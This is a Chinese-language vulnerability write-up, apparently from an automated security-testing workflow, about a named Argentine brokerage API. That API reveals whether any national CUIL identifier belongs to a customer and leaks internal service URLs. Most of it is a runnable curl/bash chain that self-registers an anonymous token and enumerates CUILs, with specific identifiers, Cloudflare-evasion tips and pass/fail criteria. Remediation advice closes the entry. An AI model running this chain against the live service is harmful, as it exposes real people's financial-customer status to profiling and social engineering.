# investments-gat 任意 CUIL 存在性 oracle + 内网下游地址反射

## 1. 结论

`GET https://investments-gat.invertironline.com/api/v1/InvestmentsSupv/user/client/{CUIL}`

- **门禁形同虚设**：只校验 Bearer 令牌签名，不校验路径里的 CUIL 是否属于令牌对应的客户。
- **令牌可自助**：`POST https://gateway-api.invertironline.com/business-account/register?api-version=1`
  用任意未注册邮箱 + 自设口令即可拿到 RS256 `access_token`，无邮箱验证、无人机校验
  （令牌签发本身另见 kb `iol-gateway-business-account-register-unauth-oauth2-token-is`）。
- **跨品牌信任**：investments-gat 直接接受该网关签发的令牌，无需在本系统注册账号。

由此得到两件事：

| 下游结果 | 网关表现 | 含义 |
|---|---|---|
| persona 存在 | **500** `application/problem+json`，`detail` 含 `The JSON value could not be converted to System.Int32. Path: $.data.id_cliente` | 下游共享人员库返回了该人数据，但 `id_cliente` 类型不匹配，反序列化在取正文前失败 |
| persona 不存在 | **404** `{"status":404,"messages":["NotFound","https://hub-proxy-supv.iol.com.ar/api/v1/Inversiones/usuario/cliente/<CUIL>"]}` | 404 与内网完整下游 URL 一起回显 |

500/404 稳定二分 ⇒ 可批量枚举「某阿根廷 CUIL 是否在 IOL/Supervielle 共享人员库中」，
并顺带泄露内网服务域名与下游路径。因为 500 卡在反序列化阶段，未取到姓名/证件正文，定级 **medium**。

同族第二个泄露面：
`GET /api/v2/MoneyDeposits/user/bank-accounts`（同令牌）→ 404，
`messages` 回显 `https://admin-productos-bancarios-api.iol.com.ar/api/MoneyDeposits/users/<令牌 sub>/bank-accounts`。
该端点客户 id 取自令牌 `sub` 而非请求参数，**本身不构成 IDOR**，只作内网拓扑泄露记录。

## 2. 前置条件

1. 目标 `investments-gat.invertironline.com` 443 公网可达。
2. 一枚匿名令牌（约 15 分钟有效）：

```http
POST /business-account/register?api-version=1 HTTP/1.1
Host: gateway-api.invertironline.com
Content-Type: application/json

{"email":"qa-<ts>@<一次性邮箱域>","password":"<REDACTED>","origen":1,"version":1}
```

   实测 200 / 1527B，返回 `access_token`、`refresh_token`，JWT `sub` 为递增数字，`iss=IOLOauthServer`。

3. 待测 CUIL 格式合法：阿根廷规则 `{20|23|24|27}` + 8 位 DNI + 1 位 mod-11 校验位。
   自造/推导时务必算对校验位；CUIL 不存在与 CUIL 非法都会 404，容易混淆。
4. 直连：`curl --noproxy '*'`（Python `requests(trust_env=False)`）。
   挂系统代理 / Clash fake-ip 会拿到代理页，造成假 200/假 404 —— 本类第一误报源。
5. 限速 ≥3.6s/请求，只读探测。

## 3. 复现步骤

```bash
G=https://gateway-api.invertironline.com
T=https://investments-gat.invertironline.com

# 0) 匿名取令牌
TOK=$(curl -sk --noproxy '*' --http1.1 -X POST "$G/business-account/register?api-version=1" \
  -H 'Content-Type: application/json' \
  -d '{"email":"qa-aptok-'"$(date +%s)"'@example-openmail.cc","password":"<REDACTED>","origen":1,"version":1}' \
  | python3 -c 'import sys,json;print(json.load(sys.stdin)["access_token"])')

# 1) 存在性 oracle —— 正向（persona 存在 → 500）
curl -s -i --noproxy '*' --http1.1 -H "Authorization: Bearer $TOK" \
  "$T/api/v1/InvestmentsSupv/user/client/20405136121"
# HTTP 500  application/problem+json
# detail: The JSON value could not be converted to System.Int32.
#         Path: $.data.id_cliente | LineNumber: 0 | BytePositionInLine: 26

# 2) 存在性 oracle —— 反向（同 DNI 换前缀 → 404 + 内网 URL）
for c in 23405136120 24405136127 27405136126; do
  curl -s --noproxy '*' --http1.1 -H "Authorization: Bearer $TOK" \
    "$T/api/v1/InvestmentsSupv/user/client/$c"; echo
  sleep 3.6
done
# HTTP 404 121B
# {"status":404,"messages":["NotFound",
#   "https://hub-proxy-supv.iol.com.ar/api/v1/Inversiones/usuario/cliente/<CUIL>"]}

# 3) 阴性对照（无令牌 → 401，证明门在应用鉴权层）
curl -s -i --noproxy '*' --http1.1 \
  "$T/api/v1/InvestmentsSupv/user/client/20405136121"
# HTTP 401 143B  application/problem+json  Unauthorized

# 4) 第二处内网主机泄露（客户 id 取自令牌 sub，非请求参数）
curl -s --noproxy '*' --http1.1 -H "Authorization: Bearer $TOK" \
  "$T/api/v2/MoneyDeposits/user/bank-accounts"
# {"status":404,"messages":["NotFound",
#   "https://admin-productos-bancarios-api.iol.com.ar/api/MoneyDeposits/users/<sub>/bank-accounts"]}
```

## 4. 判据

| 观察 | 结论 |
|---|---|
| 500 且 `detail` 含 `$.data.id_cliente` | persona **存在**（下游有记录，`id_cliente` 类型不匹配导致反序列化失败） |
| 404 且 `messages` 含 `NotFound` + `https://hub-proxy-supv.iol.com.ar/...` | persona **不存在**，同时泄露内网下游 URL |
| 同一 CUIL 重复 3 次结果一致 | 可判定为稳定 oracle，排除下游抖动 |
| 无 Authorization → 401 | 门在应用鉴权层；配合匿名可注册令牌 ⇒ 等价未授权 |
| 200 且返回正文 | 该目标已修复类型问题，可能开始回正文 —— 影响升级，需重新评估 |

## 5. 边界与影响

- **未拿到正文**：500 在反序列化阶段就被拦截，实测未回显姓名、DNI、邮箱等。不要对外声称可读 PII。
- **不是 IDOR**：路径里的 CUIL 是查询键；银行账户端点的客户 id 来自令牌 `sub`。本条影响是
  「存在性 oracle + 内部拓扑泄露」，不是跨客户数据读取。
- **实际危害**：任意匿名者可低成本判断某个阿根廷自然人是否在 IOL/Supervielle 共享人员库中
  （可用于社工前置、客户名单碰撞），并获知内部服务域名/下游路由结构。

## 6. 失败/误报排查

- **全 401**：令牌过期（约 15 分钟）或 Authorization 头被中间层剥掉；重新匿名注册取一枚。
- **任意 CUIL 恒 404**：目标已改统一错误页/换网关版本，本链失效 → 记 negative，不要硬报。
- **恒 500 但 `detail` 里没有 `$.data.id_cliente`**：下游异常形态变了，只能降级为信息泄露。
- **403 + Cloudflare `Attention Required!` 挑战页**：边缘拦截，降频、换浏览器 UA、复核 `--noproxy '*'`。
- **假 200 / 假 404**：本机代理或 fake-ip 导致，一律先 `--noproxy '*'` 复核。
- **CUIL 校验位算错**：会得到 404，与「人不存在」无法区分；先用公开算法验证校验位。

## 7. 修复建议

1. 路径中的 CUIL 必须与令牌 `sub` 绑定的客户做一致性校验（或干脆从令牌上下文取客户 id）；
2. 下游错误不要原样回显内网服务基址与完整 URL（统一错误模型 + 服务端日志留全量）；
3. `/api/v1/InvestmentsSupv/user/client/{id}` 这类「按外部标识查人」的接口加鉴权后的速率与审计；
4. 关闭或严格限制 gateway-api 的匿名注册即签发业务令牌（见 kb 1629 的修复视角）。

## 8. 证据留档

task#37 执行目录 i55982：`register.body`、`access_token.txt`、`V1.body`（存在→500）、
`W1.body`/`W2.body`/`W3.body`（不存在→404+内网 URL）、`V8.body`（无令牌→401）、
`X9.body`（bank-accounts→admin-productos-bancarios-api 泄露）。